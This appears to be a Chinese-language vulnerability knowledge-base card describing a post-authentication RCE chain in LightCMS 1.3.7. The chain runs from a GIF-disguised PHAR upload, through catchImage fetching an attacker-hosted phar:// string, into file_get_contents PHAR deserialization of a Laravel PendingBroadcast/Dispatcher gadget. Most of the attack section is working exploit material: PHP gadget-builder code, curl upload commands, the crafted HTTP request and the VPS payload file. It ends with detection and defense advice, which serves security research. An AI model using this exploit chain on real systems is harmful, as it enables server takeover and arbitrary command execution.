---
id: web-php-deserialization-lightcms-catchimage-phar-url-in-url-rce
title: LightCMS catchImage 抓图响应体被当作 URL：外层 http URL 返回内层 phar:// 字符串触发 file_get_contents 反序列化 RCE
type: scenario
domain: web
path: web/php/deserialization
technique: lightcms-catchimage-response-as-phar-url-laravel-gadget-rce
tags:
- lightcms
- laravel
- php
- phar
- deserialization
- ssrf
- image-fetch
- file-upload
- pop-chain
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V911
  verified_at: '2026-11-17T16:30:32+08:00'
  notes: 已对照原文与全部18张图核对：img03 uploadImage 直接 store 不重编码、img04 isValidImage 仅 maxSize+imageAllowFiles、img05 config/light.php imageAllowFiles 含 .gif；img08 fetchImageFile 先 filter_var(FILTER_VALIDATE_URL) 再 curl_exec；img09 isWebp 检查 substr(,8,7)=='WEBPVP8'；img10 Image::make()；img11/12 Manager.init→Decoder.init 的 switch 分支；img13 isUrl 即 filter_var(data,FILTER_VALIDATE_URL)；img14 isUrl→initFromUrl；img16 @file_get_contents($url,false,$context) 且 $url 为 phar://...；img15 上传 phar.gif 返回 200+url；img17 catchimage file=http://127.0.0.1/1.txt；img18 响应 {list:[]} 且弹出计算器。卡内 exp 与原文一致（PendingBroadcast/Dispatcher listeners[cmd]=['system']）。版本：原文 1.3.7 为目标环境，1.3.5 之前仅指原 catchImage/CVE-2021-27112 背景，未给本 PHAR 链受影响区间，已 --clear 不猜。PHP8.0 起 phar 加载不再自动反序列化 metadata 的边界表述与 PHP 8.0 变更一致。dedup 复核：最近候选为不同触发（直接 filename=phar://）或同组件 testInclude 包含，非同链。未复跑 PoC（原文截图已证）。
url: /docs/web/php/deserialization/web-php-deserialization-lightcms-catchimage-phar-url-in-url-rce/
draft: false
kb_aliases:
- LightCMS catchImage phar
- URL 套 URL 打 phar
- fetchImageFile phar 触发
- initFromUrl file_get_contents phar
- LightCMS 1.3.7 RCE
- GIF 后缀 phar 上传
---

## 一句话结论

LightCMS 后台 NEditor 的 `catchImage` 先用 curl 抓取攻击者给的 URL，再把抓到的响应体当作“图片数据”交给 Intervention Image；当响应体本身是 `phar://` 开头的字符串时，`Image::make` 的 `isUrl()` 用 `FILTER_VALIDATE_URL` 放行并进入 `initFromUrl` 的 `file_get_contents`，于是“外层 http URL 里套内层 phar URL”即可触发 PHAR metadata 反序列化，配合 Laravel `PendingBroadcast`/`Dispatcher` gadget 执行 `system` 命令。前置只需上传一个 stub 为 `GIF89a` 的 phar 并以 `.gif` 后缀通过图片白名单。

## 原理

- **上传白名单允许 gif**：`uploadImage`/`uploadVedio`/`uploadFile` 的允许后缀来自 `config/light.php` 的 `light.neditor.upload.imageAllowFiles`（含 `.png`、`.jpg`、`.gif`、`.bmp`、`.webp` 等）；`isValidImage` 只按 `imageMaxSize` 与后缀校验，不重编码内容。把 PHAR 的 stub 写成 `GIF89a<?php __HALT_COMPILER();?>`、后缀改成 `.gif`，即可存到 `upload/image/<Ym>/` 下并拿到 URL。
- **catchImage 把响应体当图片源**：`catchImage` 遍历 `file[]` 里的 URL，逐个交给 `fetchImageFile($url)`；后者先用 `filter_var($url, FILTER_VALIDATE_URL)` 校验外层 URL，再用 curl 抓取，响应体存入 `$data`。
- **双 URL 的关键一跳**：若攻击者服务器返回的内容就是内层 `phar://./upload/image/.../xxx.gif` 字符串，`$data` 即该字符串；`isWebp($data)` 检查第 8-14 字节是否为 `WEBPVP8`（不是），进入 `Image::make($data)`。
- **isUrl 放行 phar 协议**：Intervention Image 的 Decoder `init()` 依次匹配 GdResource/Imagick/InterventionImage/SplFileInfo/Binary/Url 等分支；`isUrl()` 的实现是 `filter_var($this->data, FILTER_VALIDATE_URL)`，`phar://...` 这种带 scheme 的字符串能通过校验，于是走 `initFromUrl($this->data)`。
- **file_get_contents 触发反序列化**：`initFromUrl` 最终执行 `@file_get_contents($url, false, $context)`。`phar://` 是流包装器，打开时会解析 PHAR manifest，并在 PHP < 8.0（或应用显式反序列化时）对 metadata 执行 `unserialize()`，触发 gadget。
- **Laravel gadget**：`Illuminate\Broadcasting\PendingBroadcast::__destruct()` 调 `$this->events->dispatch($this->event)`；把 `events` 设为 `Illuminate\Events\Dispatcher` 且预置 `listeners[$event] = ['system']`，`dispatch($event)` 在 `getListeners()` 取出 `['system']` 后以 `$listener($event, $payload)` 调用，即 `system($cmd)`。命令写在 `$event` 里，命令执行发生在 PHAR 反序列化阶段。
- **为什么“修复”没堵住**：原文提到 `catchImage` 在 1.3.5 之前存在 SSRF/抓取问题，作者的修复是新增 `fetchImageFile()` 对 URL 先校验再 curl；但抓取结果随后被当作图片“源”传给 Image 库，库又把任意带 scheme 的字符串当 URL 打开，导致 wrapper 注入面从“直接传 URL”变成“响应体内容”，链路仍然成立。
- **版本边界**：原文复现环境为 LightCMS 1.3.7（PHP 7.3）；PHP 8.0 起 `phar://` 打开时不再自动反序列化 metadata，需要应用显式 `unserialize()` 或旧组件才有同等效果。

## 触发条件

- 可登录 LightCMS 后台（`/admin/neditor/serve/*` 路由需要后台会话）。
- 图片上传白名单包含 `.gif` 等可用的图片后缀，且服务端只校验后缀/大小、不重新编码内容。
- 攻击者控制的 HTTP 服务器能返回 `phar://` 开头的字符串，且目标服务器 curl 可出网（或外层 URL 可指向目标自身可控文件）。
- 目标是 PHP < 8.0，或应用/组件会显式反序列化 PHAR metadata。
- `system` 等函数未被 `disable_functions` 禁用，`PendingBroadcast` 与 `Events\Dispatcher` 可自动加载。

## 利用步骤

1. 登录后台，确认 `/admin/neditor/serve/uploadimage` 与 `/admin/neditor/serve/catchimage` 可访问（上传、抓图都在 NEditor 控制器下）。
2. 本地构造 PHAR：stub 用 `GIF89a<?php __HALT_COMPILER();?>`，`setMetadata()` 放 `PendingBroadcast` gadget（`events` 为 `Dispatcher`，`listeners[$cmd] = ['system']`，`event = $cmd`）。
3. 把生成的 `phar.phar` 改名为 `phar.gif`，以 `multipart/form-data` 提交到 `uploadimage`，从响应 `url` 取得服务端保存路径，如 `/upload/image/202105/xxxx.gif`。
4. 在 VPS 上放置文本文件（如 `1.txt`），内容为内层路径：`phar://./upload/image/202105/xxxx.gif`（相对路径以目标进程工作目录为基准，也可换绝对路径）。
5. 向 `catchimage` 提交 `file=http://<vps>/1.txt`：curl 抓回该字符串 → `Image::make` → `isUrl()` 放行 → `initFromUrl` → `file_get_contents('phar://...')` → 反序列化 → `system($cmd)`。
6. 观察命令执行（示例命令可弹计算器/写文件/反弹 shell）。

## PoC

生成 PHAR（本地 PHP，`phar.readonly=Off`）：

```php
<?php
namespace Illuminate\Broadcasting {
    use Illuminate\Events\Dispatcher;
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct($cmd) {
            $this->events = new Dispatcher($cmd);
            $this->event = $cmd;
        }
    }
}
namespace Illuminate\Events {
    class Dispatcher {
        protected $listeners;
        public function __construct($event) {
            $this->listeners = [$event => ['system']];
        }
    }
}
namespace {
    $phar = new Phar('phar.phar');
    $phar->startBuffering();
    $phar->setStub('GIF89a' . '<?php __HALT_COMPILER();?>');
    $o = new Illuminate\Broadcasting\PendingBroadcast($argv[1]);
    $phar->setMetadata($o);
    $phar->addFromString('test.txt', 'test');
    $phar->stopBuffering();
}
```

```bash
# 生成后改名，经 uploadimage 上传（需后台 Cookie）
php -d phar.readonly=0 exp.php "calc"
cp phar.phar phar.gif
curl -b 'PHPSESSID=<后台会话>' \
  -F 'file=@phar.gif;type=image/gif' \
  http://target/admin/neditor/serve/uploadimage
# => {"code":200,"state":"SUCCESS","url":"http://light.com/upload/image/202105/xxxx.gif"}
```

```http
POST /admin/neditor/serve/catchimage HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
Content-Type: application/x-www-form-urlencoded

file=http://<vps>/1.txt
```

```text
# VPS 上 1.txt 的内容（内层 URL，指向第 2 步上传得到的真实路径）
phar://./upload/image/202105/xxxx.gif
```

响应为 `{"list":[]}`，同时 `system("calc")` 执行（原文在 1.3.7 弹出计算器验证）。

## 变体与关联

- 变体：内层路径换成绝对路径（`phar:///var/www/lightcms/public/upload/...`）或换其他上传点（封面图、附件）保存的文件；stub 也可用 `GIF89a` 之外的图片头做 polyglot。
- 变体：外层 URL 不一定要出网——可指向目标自身可控的静态文件；`fetchImageFile` 的 curl 也可被用于 SSRF。
- 变体：gadget 换成目标 Laravel 版本可用的 PHPGGC 链（`laravel/rce*`、`monolog/rce*`），触发点仍是 `initFromUrl` 的 `file_get_contents`。
- 关联：[[web-php-framework-laravel-ignition-debug-log-phar-rce]]（Laravel 生态另一条 PHAR 触发链）、[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]（上传图片 + `file_get_contents(phar://)` 的通用形态）、[[web-php-deserialization-laravel54-pendingbroadcast-events-dispatcher-listener-rce]]（本文所用 PendingBroadcast/Dispatcher gadget）、[[web-php-file-inclusion-lightcms-neditor-catchimage-testinclude-rce]]（同一 NEditor 组件但为 catchimage 任意文件读取 + testInclude 包含，机制不同）。
- 边界：PHP 8.0+ 不再自动反序列化 metadata、`phar://` 被禁用、上传内容被重编码、无后台会话、curl 不出网且无自托管外层文件、`system` 被禁用或 gadget 类被移除时，链路不成立。

## 检测与防御

- 检测：`catchimage` 请求参数为外部 URL、抓取响应体为 `phar://`/`php://` 等 wrapper 字符串；上传目录出现带 `GIF89a` 头且含 `__HALT_COMPILER()` 的文件；Web 访问日志中对 `upload/image/*.gif` 的 `file_get_contents`/phar 解析行为与异常命令执行。
- 防御：抓图功能只允许 `http/https`，对抓回内容做真实图片魔数校验并重编码（剥离元数据与尾随数据），禁止把响应体当作路径/URL 再打开；上传文件重新编码、随机命名并禁止脚本解析。
- 加固：禁用不必要的 `phar://` 等流包装器；升级 PHP 并保持 `phar.readonly=1`（目标端只读仍可触发，需结合包装器禁用）；后台启用强口令/二次认证并限制 NEditor 危险路由；`disable_functions` 收敛 `system` 等函数。
